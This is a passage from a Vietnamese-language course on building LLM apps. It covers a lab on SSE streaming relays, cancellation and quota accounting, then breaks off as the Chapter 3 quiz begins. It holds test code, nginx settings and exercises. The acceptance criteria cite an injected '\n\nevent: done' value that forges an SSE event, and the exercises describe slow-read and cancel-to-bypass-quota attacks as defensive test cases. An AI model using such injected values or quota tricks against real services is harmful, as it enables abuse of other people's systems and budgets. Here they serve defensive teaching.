          if (data === '[DONE]' || myTurn !== activeTurnId) return;
          const d = JSON.parse(data).choices?.[0]?.delta?.content ?? '';
          uiText += d;
        },
      });
      for await (const ch of res.body) {
        if (myTurn !== activeTurnId) break;
        parser.feed(ch);
      }
    } catch {
      // Turn 1 bi huy boi Turn 2
    }
  };
  const logIndexBeforeTurn1 = srvLlm.nhatKy.length;
  const p1 = startTurn('turn1');
  await new Promise((r) =&gt; setTimeout(r, 95));
  const p2 = startTurn('turn2');
  await Promise.all([p1, p2]);
  await new Promise((r) =&gt; setTimeout(r, 60));
  const turn1Aborted = srvLlm.nhatKy[logIndexBeforeTurn1]?.huy === true;
  const leakedTurn1 = uiText.includes('A101_');
  const passD = turn1Aborted &amp;&amp; !leakedTurn1 &amp;&amp; uiText.includes('B201');
  checks.push(['Audit D (turnId Race Guard)', passD]);
  console.log(
    &#96;[Audit D] turn1Aborted=&#36;{turn1Aborted} | leakedTurn1=&#36;{leakedTurn1} | finalUiText="&#36;{uiText}" =&gt; &#36;{passD ? '[PASS]' : '[FAIL]'}&#96;
  );

  const passed = checks.filter(([, ok]) =&gt; ok).length;
  console.log(&#96;=== STREAM AUDIT SUMMARY: &#36;{passed}/&#36;{checks.length} [PASS] ===&#96;);
} finally {
  await new Promise((r) =&gt; {
    srvDropTcp.closeAllConnections?.();
    srvDropTcp.close(r);
  });
  await new Promise((r) =&gt; {
    srvProxy.closeAllConnections?.();
    srvProxy.close(r);
  });
  await srvLlm.dong();
}</code></pre>

<p>Output chạy thật của <code>node chay/llm-3-5-lab/03-giai-stream-audit-suite.mjs</code> (một lần chạy trên máy soạn macOS arm64, Node v26.8.1):</p>
<div class="out">[Audit A] 7B(410 chunks): exact=true err=0 | 1B(2869 chunks): exact=true err=0 =&gt; [PASS]
[Audit B] normal=COMPLETED(save=true) | cut=TRUNCATED_MAX_TOKENS(save=false) | drop=INCOMPLETE_STREAM(save=false) | guard=GUARD_ABORTED(save=false) =&gt; [PASS]
[Audit C] SimBufferON: first=419ms spread=0% (FAKE_OR_BUFFERED_STREAM) | SimNoBuffer: first=40ms spread=86% (REAL_STREAMING) | Direct: first=39ms spread=87% (REAL_STREAMING) =&gt; [PASS]
[Audit D] turn1Aborted=true | leakedTurn1=false | finalUiText="Phòng B201 còn trống ca chiều." =&gt; [PASS]
=== STREAM AUDIT SUMMARY: 4/4 [PASS] ===</div>

<p><strong>Đưa lên VPS của bạn với khoá API thật và nginx</strong> (đoạn cấu hình này là minh hoạ và <em>không</em> chạy trong bài — lưu ý Audit C phía trên chỉ dùng proxy Node tự viết chọn cứng có đệm hay không theo URL <code>/proxy-buffer-on</code> vs <code>/proxy-no-buffer</code>, là <strong>bản mô phỏng</strong> chỉ chứng minh cách đo <code>Spread%</code> chứ <strong>không</strong> chứng minh nginx thật tôn trọng header <code>X-Accel-Buffering</code>. Khi triển khai qua nginx thật, hãy tự kiểm bằng lệnh <code>curl -N -X POST https://ten-mien-cua-ban/api/labflow/assist -H "Content-Type: application/json" -d '{"studentId":"SE180101","mode":"chat_stream","message":"xin chao"}'</code> để tận mắt thấy từng dòng chữ chảy dần):</p>
<pre><code class="language-text"># /etc/nginx/conf.d/labflow-ai.conf (tuyen rieng cho streaming AI)
location /api/labflow/assist {
    proxy_pass http://127.0.0.1:4000;
    proxy_http_version 1.1;
    proxy_set_header Connection "";
    proxy_buffering off;               # Khong gom dem cac mau SSE
    proxy_cache off;
    gzip off;                          # Tranh gzip giu chu cho du bo dem moi nen
    proxy_ignore_client_abort off;     # Day la gia tri mac dinh cua nginx; ghi tuong minh de tranh dat nham thanh on
    proxy_read_timeout 120s;           # Khoang lang toi da giua 2 lan doc (chi hop voi : ping khi ping chay deu suot luc im lang)
}
# Bien moi truong phia backend (tuyet doi khong nhung khoa vao code hay trinh duyet):
# OPENAI_API_KEY=...  ANTHROPIC_API_KEY=...  LLM_MODEL_CHAT=...  LLM_MODEL_FAST=...
# ENABLE_BACKGROUND_AI=false</code></pre>

<h3>🚀 Thử thách thêm (dành cho người muốn đi sâu hơn)</h3>
<ul>
  <li><strong>Thêm ca kiểm thử tấn công đọc chậm (Slow-Read) vào Phần 1:</strong> Dùng <code>http.request</code> tạo một client gọi <code>res.pause()</code> ngay sau khi nhận sự kiện <code>meta</code> đầu tiên và giữ socket không xả. Hạ <code>highWaterMark</code> của socket Express hoặc gửi mẩu chữ lớn hơn để xác nhận <code>writeSseWithTimeout()</code> kích hoạt <code>SLOW_CLIENT_TIMEOUT</code>, huỷ upstream (<code>llmAborted=true</code>), và trả sạch cả slot đồng thời lẫn timer heartbeat.</li>
  <li><strong>Đo ITL p95 và ghi nhật ký đo lường (telemetry) JSON có cấu trúc:</strong> Mở rộng khối <code>finally</code> của Phần 1 để ghi một dòng log JSON cho mỗi luồng (<code>ttftMs</code>, <code>itlP95Ms</code>, <code>spreadPct</code>, <code>exitReason</code>, <code>billedTokens</code> — không ghi tin nhắn thô của sinh viên hay bí mật) sẵn sàng đẩy vào bảng theo dõi như trong khoá <a href="/courses/observability-monitoring">Observability &amp; Monitoring</a>.</li>
  <li><strong>Kiểm thử tắt server êm (graceful shutdown) giữa lúc đang stream:</strong> Trên bản sao của <code>02-giai-labflow-sprint3.mjs</code>, gọi <code>shutdownAbort.abort('SIGTERM')</code> sau 100 ms khi luồng dài đang chảy và xác nhận client nhận được <code>event: error</code> mang mã <code>SERVER_SHUTDOWN</code>, upstream dừng ngay lập tức, và phần token đã sinh vẫn được ghi sổ trong <code>finally</code>.</li>
</ul>

<h3>🛠 Mốc dự án 3: Nâng cấp đề tài dự án của bạn với Streaming SSE &amp; Huỷ Xuyên Suốt Chương 3</h3>
<p>Mốc này nối tiếp trực tiếp <strong>đề tài dự án xuyên suốt bạn đã đăng ký ở <a href="/courses/llm-apps/learn?lessonSlug=llm-0-8-bat-dau-tai-day">Bài 0.8</a>, dựng khung ở <a href="/courses/llm-apps/learn?lessonSlug=llm-0-3-lab">Mốc 0</a>, gia cố ở <a href="/courses/llm-apps/learn?lessonSlug=llm-1-5-lab">Mốc 1</a> và chuẩn hoá prompt/eval ở <a href="/courses/llm-apps/learn?lessonSlug=llm-2-5-lab">Mốc 2</a></strong>. Áp đủ năm tầng streaming của Sprint 3 vào đúng miền nghiệp vụ của bạn:</p>

<table>
  <thead>
    <tr><th>Đề tài dự án (từ Bài 0.8)</th><th>Phần bạn nâng cấp ở Mốc dự án 3</th></tr>
  </thead>
  <tbody>
    <tr><td>1. Trợ lý LabFlow (mặc định)</td><td>Dựng <code>POST /api/labflow/assist</code> đủ 3 làn (<code>chat_stream</code> SSE, <code>classify_sync</code> JSON, <code>nightly_digest</code> mặc định TẮT), relay SSE bọc JSON chuẩn hoá 2 SDK, nhịp tim <code>: ping</code> khi prefill, huỷ xuyên suốt bằng <code>res.on('close')</code> + <code>AbortSignal.any()</code>, hạch toán trong <code>finally</code> và Bộ Kiểm Toán Luồng 4 phép kiểm.</td></tr>
    <tr><td>2. Trợ lý hỗ trợ kỹ thuật (Helpdesk)</td><td>Stream lời hướng dẫn xử lý sự cố dần dần qua SSE trong khi giữ bước phân loại mức độ ưu tiên ticket ở làn JSON không stream; chặn SSE Frame Injection khi khách dán stack trace có nhiều dòng trống; huỷ luồng cũ bằng <code>turnId</code> khi nhân viên chuyển sang ticket khác.</td></tr>
    <tr><td>3. Trợ lý học tập &amp; ôn thi</td><td>Stream gợi ý giải bài từng bước qua SSE kèm nhịp tim prefill khi bài toán suy luận lâu; bấm Dừng thì ngắt ngay upstream nhưng giữ lại các gợi ý đã hiện; đặt trần luồng đồng thời theo sinh viên và ghi sổ hạn mức trong <code>finally</code> để chịu tải tuần thi.</td></tr>
    <tr><td>4. Bot đặt lịch phòng khám / nhà hàng</td><td>Giữ bước tra cứu khung giờ / phân loại ý định chạy đồng bộ không stream, còn câu trả lời tư vấn chảy qua SSE; đặt chốt <code>maxChars</code> chặn model nói dài vô hạn; dùng <code>StreamAccumulator</code> để câu bị cắt cụt hoặc đứt mạng không bao giờ được lưu như lịch đã xác nhận.</td></tr>
    <tr><td>5. Trình tóm tắt họp &amp; trích việc (Action Extractor)</td><td>Stream bản tóm tắt cuộc họp dài qua SSE có nhịp tim <code>: ping</code> để vượt ngưỡng cắt 524 của Cloudflare với biên bản dày; khoá tác vụ tổng hợp đêm mặc định TẮT qua biến môi trường; kiểm chứng 100% nguyên vẹn tiếng Việt UTF-8 khi cắt gói 1 byte.</td></tr>
    <tr><td>6. Đề tài tự chọn của bạn</td><td>Cài đủ 5 tầng Sprint 3 (định tuyến 3 làn + Zod <code>.strict()</code>, relay SSE 2 SDK không buffer bọc JSON + <code>: ping</code>, huỷ xuyên suốt bằng <code>res.on('close')</code> + <code>AbortSignal.any()</code>, chốt đồng thời + ghi sổ hạn mức trong <code>finally</code>, và Bộ Kiểm Toán Luồng 4 phép kiểm).</td></tr>
  </tbody>
</table>

<p><strong>Đầu ra cần commit trong repo dự án của bạn cho Mốc dự án 3:</strong></p>
<ol>
  <li><code>src/ai/streaming-gateway.mjs</code> (hoặc <code>.ts</code>) — Cổng Streaming SSE Mốc 3 (điều chỉnh từ <code>02-giai-labflow-sprint3.mjs</code>) và <code>scripts/stream-audit.mjs</code> (hoặc <code>tests/stream-audit.mjs</code>, điều chỉnh từ <code>03-giai-stream-audit-suite.mjs</code>) chạy cục bộ đạt đủ 8 ca gateway và <code>4/4 [PASS]</code> với <code>activeStreams=0</code>, <code>activeHeartbeats=0</code>.</li>
  <li><code>docs/milestone-3-streaming-sse.md</code> — tài liệu kiến trúc &amp; đo đạc ghi rõ: (a) endpoint nào dùng SSE, endpoint nào dùng JSON đồng bộ và tác vụ nền nào mặc định TẮT, (b) hợp đồng sự kiện SSE thống nhất kèm chống tiêm khung &amp; lọc XSS phía client, (c) cấu hình nginx (<code>deploy/nginx-ai-streaming.conf</code>: <code>proxy_buffering off</code>, giữ tường minh <code>proxy_ignore_client_abort off</code>) cùng chiến lược nhịp tim, (d) cách hạch toán token khi stream bị huỷ trong <code>finally</code>, và (e) <strong>2 con số bắt buộc đo trên model thật (không dùng số của máy chủ giả): <code>TTFT</code> (ms) và <code>Spread%</code></strong> (kèm log kiểm bằng <code>curl -N</code> nếu đã đặt sau nginx thật).</li>
</ol>

<div class="callout ok"><p><strong>🎯 Đạt khi (Mốc dự án 3):</strong></p><ul><li>Đã commit <code>src/ai/streaming-gateway.mjs</code> và <code>scripts/stream-audit.mjs</code>; luồng chat tương tác chảy dần thật (<code>Spread% &gt;= 40%</code>) qua SSE bọc JSON thống nhất trên cả OpenAI lẫn Anthropic, <code>classify_sync</code> có cộng sổ quota và trả HTTP <code>502</code> khi JSON hỏng, còn tác vụ nền mặc định trả HTTP 503.</li><li>Khoảng lặng sau header phát nhịp tim <code>: ping</code> theo độ im lặng, lỗi upstream <code>429</code> trước <code>headersSent</code> trả HTTP 429 JSON kèm <code>Retry-After</code>, Zod <code>.strict()</code> production không chứa cờ test, và dữ liệu chứa <code>&#92;n&#92;nevent: done</code> cho <code>forgedDone=false</code>.</li><li>Nút Dừng, hard timeout và chốt <code>maxChars</code> đều ngắt được upstream (<code>llmAborted=true</code>), giữ nguyên phần chữ đã nhận mà không hiện lỗi đỏ, cộng sổ hạn mức ngay trong <code>finally</code> (chặn lặp lại bằng HTTP 429), và nhả sạch tài nguyên (<code>activeStreams=0</code>, <code>activeHeartbeats=0</code>).</li><li>Bộ Kiểm Toán Luồng 4 phép kiểm in <code>4/4 [PASS]</code> (kể cả cắt gói 1 byte UTF-8 tiếng Việt) và đã commit <code>docs/milestone-3-streaming-sse.md</code> có đủ <strong><code>TTFT</code> và <code>Spread%</code> đo trên model thật</strong>.</li></ul></div>

<p>Nhìn cách Mốc dự án 3 nối tiếp Mốc 0–2 tới phần còn lại của khoá học (khớp với <a href="/roadmap/ai-engineer">lộ trình AI Engineer</a> và <a href="/roadmap/backend">lộ trình Backend</a>):</p>
<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">0–2</span><div class="lz-nbody"><div class="lz-ntitle">Mốc 0–2 (Đã xong) — Gateway, Lõi Chat chịu tải &amp; Bộ máy Prompt/Eval</div><div class="lz-nsub">Adapter 2 giao thức, lịch sử cuộn, cầu dao lỗi, prompt 5 vùng có phiên bản, kho few-shot đã kiểm toán, CoT Leak Guard &amp; Cổng CI (<a href="/courses/llm-apps/learn?lessonSlug=llm-0-3-lab">Lab 0</a>, <a href="/courses/llm-apps/learn?lessonSlug=llm-1-5-lab">Lab 1</a>, <a href="/courses/llm-apps/learn?lessonSlug=llm-2-5-lab">Lab 2</a>).</div></div></div>
  <div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Mốc 3 (Hiện tại) — Cổng Streaming SSE &amp; Huỷ Xuyên Suốt</div><div class="lz-nsub">Định tuyến 3 làn, relay SSE 2 SDK không đệm, nhịp tim prefill, chống SSE Injection, <code>res.on('close')</code> + <code>AbortSignal.any()</code>, hạch toán trong <code>finally</code> &amp; Bộ Kiểm Toán 4 phép. Tiếp theo: <a href="/courses/llm-apps/learn?lessonSlug=llm-3-6-quiz">Kiểm tra Chương 3</a>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">4–5</span><div class="lz-nbody"><div class="lz-ntitle">Chương 4–5 — Output có cấu trúc &amp; Tool Calling</div><div class="lz-nsub">Ép JSON Schema cứng (<a href="/courses/llm-apps/learn?lessonSlug=llm-4-1-vi-sao-structured">4.1</a>, <a href="/courses/llm-apps/learn?lessonSlug=llm-4-2-json-schema">4.2</a>) và cho model gọi tool tra phòng/CSDL an toàn (<a href="/courses/llm-apps/learn?lessonSlug=llm-5-1-tool-la-gi">5.1</a>).</div></div></div>
  <div class="lz-node"><span class="lz-badge">6–10</span><div class="lz-nbody"><div class="lz-ntitle">Chương 6–10 — Trần chi phí, An toàn &amp; Stack Production</div><div class="lz-nsub">Đặt trần tiền theo ngày (<a href="/courses/llm-apps/learn?lessonSlug=llm-6-2-uoc-luong-chi-phi">6.2</a>), phòng thủ prompt injection nhiều tầng (<a href="/courses/llm-apps/learn?lessonSlug=llm-7-2-phong-thu">7.2</a>), giao diện chat Node + React hoàn chỉnh (<a href="/courses/llm-apps/learn?lessonSlug=llm-8-1-backend-node">8.1</a>, <a href="/courses/llm-apps/learn?lessonSlug=llm-8-2-frontend-stream">8.2</a>), bản Python/FastAPI <code>StreamingResponse</code> (<a href="/courses/llm-apps/learn?lessonSlug=llm-9-1-backend-fastapi">9.1</a>, và sẽ học sâu thêm ở khoá <a href="/courses/fastapi">FastAPI</a>), hàng đợi chạy nền (<a href="/courses/background-jobs">Queues &amp; Background Jobs</a>) và Dự án cuối khoá (<a href="/courses/llm-apps/learn?lessonSlug=llm-10-2-xay-dung">10.2</a>).</div></div></div>
</div>

<h3>🏢 Ở công ty làm thế nào</h3>
<ul>
  <li><strong>Ghi log có cấu trúc cho từng luồng ngay trong <code>finally</code>:</strong> Các cổng AI production luôn ghi 1 dòng log JSON cho mỗi luồng kết thúc hoặc bị huỷ, gồm <code>exitReason</code> (<code>completed</code>, <code>client_disconnected</code>, <code>stream_timeout</code>, <code>max_chars_exceeded</code>, <code>slow_client_timeout</code>, <code>upstream_error</code>, <code>server_shutdown</code>), <code>ttftMs</code>, <code>spreadPct</code> và <strong>chi phí mỗi luồng</strong> (<code>inputTokens</code>, <code>outputTokens</code>, <code>usageSource</code>, chi phí USD ước lượng) — tuyệt đối không log nguyên văn tin nhắn nhạy cảm hay PII. Đội vận hành vẽ biểu đồ <strong>TTFT p95</strong> và tỉ lệ huỷ để phát hiện sớm nhà cung cấp chậm, prompt quá dài hoặc ai đó vô tình bật lại đệm proxy.</li>
  <li><strong>Gói chung helper huỷ luồng &amp; kiểm <code>curl -N</code> sau mỗi lần đổi proxy:</strong> Team backend gom <code>res.on('close')</code> + <code>!res.writableEnded</code>, <code>AbortSignal.timeout()</code> và <code>SIGTERM</code> vào một hàm dùng chung <code>createStreamSignal(res, { maxMs })</code> để không route nào quên nối huỷ Chặng 2, đồng thời luôn chạy <code>curl -N</code> kiểm streaming thật mỗi khi sửa cấu hình nginx hoặc CDN.</li>
</ul>

<h3>🎤 Phỏng vấn viên sẽ hỏi</h3>
<div class="callout ok">
<ol>
  <li><strong>Chat LLM nên dùng SSE hay WebSocket?</strong> Mặc định chọn <strong>SSE</strong>: dòng token chảy một chiều từ server xuống client, chạy trên HTTP/1.1 &amp; HTTP/2 tiêu chuẩn nên ăn khớp ngay với header xác thực, load balancer và CDN (khi đã tắt đệm), không tốn gánh nâng cấp kết nối hay sticky-session như WebSocket. Chỉ chọn WebSocket khi cần hai chiều độ trễ thấp (như gọi thoại/audio thời gian thực).</li>
  <li><strong>Vì sao trên Express 5 phải dùng <code>res.on('close')</code> chứ không phải <code>req.on('close')</code>?</strong> Vì middleware <code>express.json()</code> đã đọc cạn phần thân <code>POST</code> trước khi route chạy, nên <code>req</code> phát sự kiện <code>'close'</code> ngay lập tức kể cả trên kết nối hoàn toàn khoẻ mạnh. Phải lắng nghe <code>res.on('close')</code> kèm điều kiện <code>if (!res.writableEnded)</code> để phân biệt khách rời ngang với server tự <code>res.end()</code>.</li>
  <li><strong>Huỷ stream giữa chừng thì nhà cung cấp LLM có còn tính tiền không?</strong> <strong>Có.</strong> Bạn vẫn bị tính tiền toàn bộ input token đã prefill cùng phần output token đã sinh tới thời điểm upstream nhận ra kết nối đã đóng (cộng vài token đang trên đường truyền). Việc huỷ giúp tiết kiệm phần token chưa sinh phía sau — và vì luồng huỷ không có khung <code>usage</code> cuối nên bắt buộc phải ghi sổ (số thật hoặc ước lượng) trong <code>finally</code> để chặn trốn hạn mức.</li>
  <li><strong>Làm sao biết một endpoint đang "stream thật" hay "stream giả" (bị gom đệm)?</strong> Đừng tin header <code>Content-Type: text/event-stream</code>. Hãy đo <strong>TTFT</strong> và <strong>Spread%</strong> (<code>(lastDeltaMs - firstDeltaMs) / totalMs × 100%</code>) hoặc nhìn trực tiếp bằng <code>curl -N</code>. Stream thật có TTFT thấp và các mẩu chữ rải đều theo thời gian (<code>Spread%</code> cao); stream giả im lặng tới cuối rồi xả sạch trong 1 ms (<code>TTFT ≈ totalMs</code>, <code>Spread% ≈ 0%</code>).</li>
</ol>
</div>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
  <ol>
    <li>Chạy <code>node chay/llm-3-5-lab/01-starter-hong.mjs</code> và đối chiếu từng dòng trong 5 lỗi in ra về đúng bài học Chương 3 (3.1, 3.2, 3.3 hay 3.4) giải quyết lỗi đó.</li>
    <li>Chạy <code>node chay/llm-3-5-lab/02-giai-labflow-sprint3.mjs</code>, sau đó sửa trên bản sao đặt <code>CONFIG.dailyTokenCap = 60</code> và chạy lại để thấy Case 7 chặn kẻ tấn công sớm hơn (ngay ở <code>#4:HTTP_429(DAILY_QUOTA_EXCEEDED)</code> thay vì <code>#5</code>).</li>
    <li>Trên bản sao <code>02-giai-labflow-sprint3.mjs</code>, hạ <code>CONFIG.maxChars</code> từ <code>140</code> xuống <code>90</code> rồi chạy lại; xác nhận Case 8 cắt model chạy tràn ở mức <code>kept&lt;=90</code> kèm <code>llmAborted=true</code> và <code>activeStreams=0</code>.</li>
    <li>Chạy <code>node chay/llm-3-5-lab/03-giai-stream-audit-suite.mjs</code>, rồi thử thay tạm dòng <code>dec.decode(chunkBytes, { stream: true })</code> trong <code>createSseFrameParser()</code> bằng <code>Buffer.from(chunkBytes).toString('utf8')</code> và chạy lại để tận mắt thấy Audit A lập tức chuyển sang <code>[FAIL]</code> trên các mảnh cắt 1 byte và 7 byte tiếng Việt. Vì sao mảnh 1 byte lập tức hỏng? Vì một chữ tiếng Việt có dấu như <code>"ờ"</code> hay <code>"ở"</code> chiếm <strong>3 byte UTF-8</strong>; cắt giữa 3 byte mà không giữ trạng thái giải mã sẽ biến từng nửa lẻ thành ký tự lỗi <code>U+FFFD</code>, làm sai chuỗi và vỡ <code>JSON.parse</code>.</li>
  </ol>
  <p><strong>Đạt khi:</strong> Hạ <code>CONFIG.dailyTokenCap</code> chặn vòng lặp trốn hạn mức sớm hơn, hạ <code>CONFIG.maxChars</code> giữ chữ cắt tràn ở <code>&lt;=90</code> ký tự với <code>llmAborted=true</code>, và bỏ <code>{ stream: true }</code> làm Audit A báo lỗi rõ ràng trên chữ UTF-8 nhiều byte.</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">TTFT &amp; Spread% (Thời gian chữ đầu &amp; độ trải luồng)</span><span class="v">TTFT đo độ trễ tới mẩu chữ đầu tiên; <code>Spread%</code> cho biết các mẩu chữ thật sự chảy rải theo thời gian hay bị gom đệm rồi xả một cục ("stream giả").</span></div>
  <div class="kv"><span class="k">3-Lane AI Routing (Định tuyến AI 3 làn)</span><span class="v">Tách rõ chat tương tác (<code>chat_stream</code> SSE), việc máy đọc ngắn (<code>classify_sync</code> JSON) và việc chạy nền (<code>nightly_digest</code> khoá TẮT mặc định).</span></div>
  <div class="kv"><span class="k">Stateful UTF-8 SSE Parser (Bộ phân tích SSE có trạng thái UTF-8)</span><span class="v">Parser chuẩn WHATWG giữ một <code>TextDecoder({ stream: true })</code> và bộ đệm dòng xuyên suốt để chữ tiếng Việt nhiều byte sống sót qua mọi phép cắt gói 1 byte / 7 byte.</span></div>
  <div class="kv"><span class="k">StreamAccumulator (Bộ ghép luồng theo máy trạng thái)</span><span class="v">Thành phần theo dõi delta, <code>finish_reason</code> và sự kiện kết thúc để phân biệt <code>COMPLETED</code> với luồng bị cắt <code>max_tokens</code>, đứt TCP giữa chừng hay bị chốt bảo vệ ngắt trước khi lưu lịch sử.</span></div>
  <div class="kv"><span class="k">Zero-Buffer SSE Relay (Bộ chuyển tiếp SSE không gom đệm)</span><span class="v">Tổ hợp header (<code>X-Accel-Buffering: no</code>, <code>Cache-Control: no-cache, no-transform</code>, <code>res.flushHeaders()</code>) và cấu hình nginx <code>proxy_buffering off</code> để chữ chảy ngay ra trình duyệt.</span></div>
  <div class="kv"><span class="k">SSE Frame Injection (Tiêm khung sự kiện SSE)</span><span class="v">Lỗ hổng thuộc OWASP LLM05 khi chuỗi <code>&#92;n&#92;n</code> trong văn bản chưa bọc tạo ra sự kiện SSE giả; luôn mã hoá payload qua <code>JSON.stringify()</code> giúp chặn tiêm khung SSE (riêng XSS hay markdown độc khi hiển thị phía client vẫn phải dùng <code>textContent</code> hoặc bộ render markdown đã lọc, không dùng <code>innerHTML</code>; còn prompt injection là chuyện khác và không thể chặn 100%).</span></div>
  <div class="kv"><span class="k">res.on('close') + AbortSignal.any() (Bắt ngắt kết nối &amp; gộp tín hiệu huỷ)</span><span class="v">Mẫu chuẩn trên Express 5 để dẫn tín hiệu khách rời đi (khi <code>!res.writableEnded</code>), hard timeout, chốt chống tràn và tắt server xuống tận SDK LLM.</span></div>
  <div class="kv"><span class="k">finally Quota Accounting (Hạch toán hạn mức trong finally)</span><span class="v">Ghi sổ token thật hoặc ước lượng ngay trong khối <code>finally</code> (thay vì chỉ ở <code>done</code>) để chặn đòn huỷ-trước-done trốn phí (OWASP LLM10) đồng thời nhả timer và slot.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
  <li>Không stream tràn lan: chia mọi tính năng AI thành 3 làn (chat SSE, phân loại JSON đồng bộ có cộng sổ quota và bọc <code>try/catch</code> trả 502 khi JSON hỏng, và tác vụ nền mặc định TẮT) phía sau cửa kiểm Zod <code>.strict()</code> thuần production (không chứa cờ test) và <code>StreamAdmissionGuard</code>.</li>
  <li>Chuẩn hoá luồng OpenAI và Anthropic sau một bộ relay backend phát sự kiện bọc JSON (<code>meta</code>/<code>delta</code>/<code>done</code>/<code>error</code>) — giữ kín khoá API ở server, trả HTTP JSON sạch khi lỗi trước <code>headersSent</code> và chặn tiêm khung SSE (phía client vẫn phải dùng <code>textContent</code> hoặc bộ render markdown đã lọc, không dùng <code>innerHTML</code> để tránh XSS; còn prompt injection là chuyện khác và không thể chặn 100%).</li>
  <li>Triệt tiêu bộ đệm trên Express, tầng nén và nginx (<code>X-Accel-Buffering: no</code>, <code>proxy_buffering off</code>, tự kiểm trên nginx thật bằng <code>curl -N</code>), chạy nhịp tim <code>: ping</code> theo độ im lặng qua pha chờ sau header lẫn khoảng im giữa luồng (nắm rõ đánh đổi 524 trước header) và luôn đo <code>Spread%</code> để bắt "stream giả".</li>
  <li>Đọc SSE thô bằng <code>TextDecoder({ stream: true })</code> có trạng thái và phân loại bằng <code>StreamAccumulator</code> để câu bị cắt cụt hay đứt mạng giữa luồng không bao giờ bị lưu nhầm vào lịch sử chính thức.</li>
  <li>Dẫn tín hiệu huỷ xuyên suốt bằng <code>res.on('close')</code> + <code>!res.writableEnded</code> (tránh bẫy <code>req.on('close')</code> sau <code>express.json()</code>) và <code>AbortSignal.any()</code>, xử lý trọn vẹn cả thoát êm của OpenAI lẫn <code>APIUserAbortError</code> của Anthropic.</li>
  <li>Luôn dừng heartbeat, nhả slot đồng thời và cộng sổ hạn mức token ngay trong <code>finally</code> để không zombie stream hay đòn huỷ-trước-done nào có thể rút cạn RAM VPS hoặc ngân sách API của bạn.</li>
</ul>

<a class="link-card" href="https://platform.openai.com/docs/api-reference/chat" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OpenAI Chat Completions API Reference</span><span class="lc-sub">Đặc tả chính thức cho stream: true, stream_options.include_usage, các mẩu delta, finish_reason và dấu kết thúc [DONE].</span></span>
</a>
<a class="link-card" href="https://docs.anthropic.com/en/api/messages" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Anthropic Messages API Documentation</span><span class="lc-sub">Tài liệu chính thức về chuỗi sự kiện stream Messages (message_start, content_block_delta, message_delta, message_stop) và báo cáo usage.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/API/Server-sent_events" target="_blank" rel="noopener">
  <span class="lc-ico">📡</span>
  <span class="lc-body"><span class="lc-title">MDN — Server-Sent Events (SSE)</span><span class="lc-sub">Tài liệu chuẩn web về định dạng text/event-stream, dòng chú thích giữ kết nối và giới hạn kết nối HTTP/1.1 vs HTTP/2.</span></span>
</a>
<a class="link-card" href="https://html.spec.whatwg.org/multipage/server-sent-events.html" target="_blank" rel="noopener">
  <span class="lc-ico">📐</span>
  <span class="lc-body"><span class="lc-title">WHATWG HTML Living Standard — Server-Sent Events</span><span class="lc-sub">Đặc tả chuẩn hoá giải mã UTF-8, chuẩn hoá CRLF, bỏ qua dòng chú thích và tách khung theo hai lần xuống dòng.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/API/AbortController" target="_blank" rel="noopener">
  <span class="lc-ico">🛑</span>
  <span class="lc-body"><span class="lc-title">MDN — AbortController &amp; AbortSignal</span><span class="lc-sub">Tài liệu chuẩn cho AbortController, AbortSignal.timeout() và gộp nhiều nguồn tín hiệu huỷ bằng AbortSignal.any().</span></span>
</a>
<a class="link-card" href="https://genai.owasp.org/llm-top-10/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10 for LLM Applications</span><span class="lc-sub">Hướng dẫn bảo mật cho Improper Output Handling (LLM05) và Unbounded Consumption / Denial of Wallet (LLM10).</span></span>
</a>
</div>
`,
    },
    {
      title: "3.6 — Chapter 3 quiz|||3.6 — Kiểm tra Chương 3",
      slug: "llm-3-6-quiz",
      type: "QUIZ",
      isFreePreview: true,
      description: "Tám câu tình huống tổng hợp Chương 3: đo TTFT và Spread% bắt stream giả cùng định tuyến 3 làn, định dạng SSE và khung usage trên OpenAI vs Anthropic, parser SSE giữ UTF-8 tiếng Việt và StreamAccumulator, chuyển tiếp POST + fetch qua Express và nginx không đệm, lỗi trước/sau headersSent với chặn tiêm khung SSE và backpressure, AbortController và turnId phía client, bẫy req.on('close') cùng AbortSignal.any() và thoát êm của SDK, và khoá lỗ hổng huỷ trốn hạn mức cùng ranh giới timeout.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 3 · Lesson 3.6 · Quiz</span>
<h2>Check what stuck from Chapter 3 before moving to Chapter 4</h2>
<p class="lead">Eight real-world streaming, SSE relay, and cancellation scenarios covering every lesson of Chapter 3 — UX metrics (<code>TTFT</code>, <code>ITL</code>, <code>Spread%</code>) and three-lane AI routing, OpenAI vs Anthropic stream wire formats and <code>usage</code> frames, UTF-8-safe raw SSE parsing and <code>StreamAccumulator</code>, zero-buffering Express + nginx relays via <code>POST</code> + <code>fetch</code>, pre- vs post-<code>headersSent</code> errors with SSE injection vs XSS separation and slow-client backpressure defenses, client-side <code>AbortController</code> + <code>turnId</code>, the Express <code>req.on(&#39;close&#39;)</code> trap + <code>AbortSignal.any()</code>, and closing Cancel-to-Bypass-Quota leaks from Lab 3. You have 12 minutes; answer from memory before looking back.</p>

<div class="callout ok"><p><strong>Target: 7/8.</strong> The questions follow the exact order of Chapter 3 (<a href="/courses/llm-apps/learn?lessonSlug=llm-3-1-vi-sao-streaming">3.1</a> → <a href="/courses/llm-apps/learn?lessonSlug=llm-3-2-stream-api">3.2</a> → <a href="/courses/llm-apps/learn?lessonSlug=llm-3-3-sse-web">3.3</a> → <a href="/courses/llm-apps/learn?lessonSlug=llm-3-4-huy-stream">3.4</a> → <a href="/courses/llm-apps/learn?lessonSlug=llm-3-5-lab">3.5 Lab</a>). Once you reach 7/8, you are ready to move on to <a href="/courses/llm-apps/learn?lessonSlug=llm-4-1-vi-sao-structured">Lesson 4.1 — Why free-text output breaks code</a>.</p></div>

<h3>Self-check before you start</h3>
<ul>
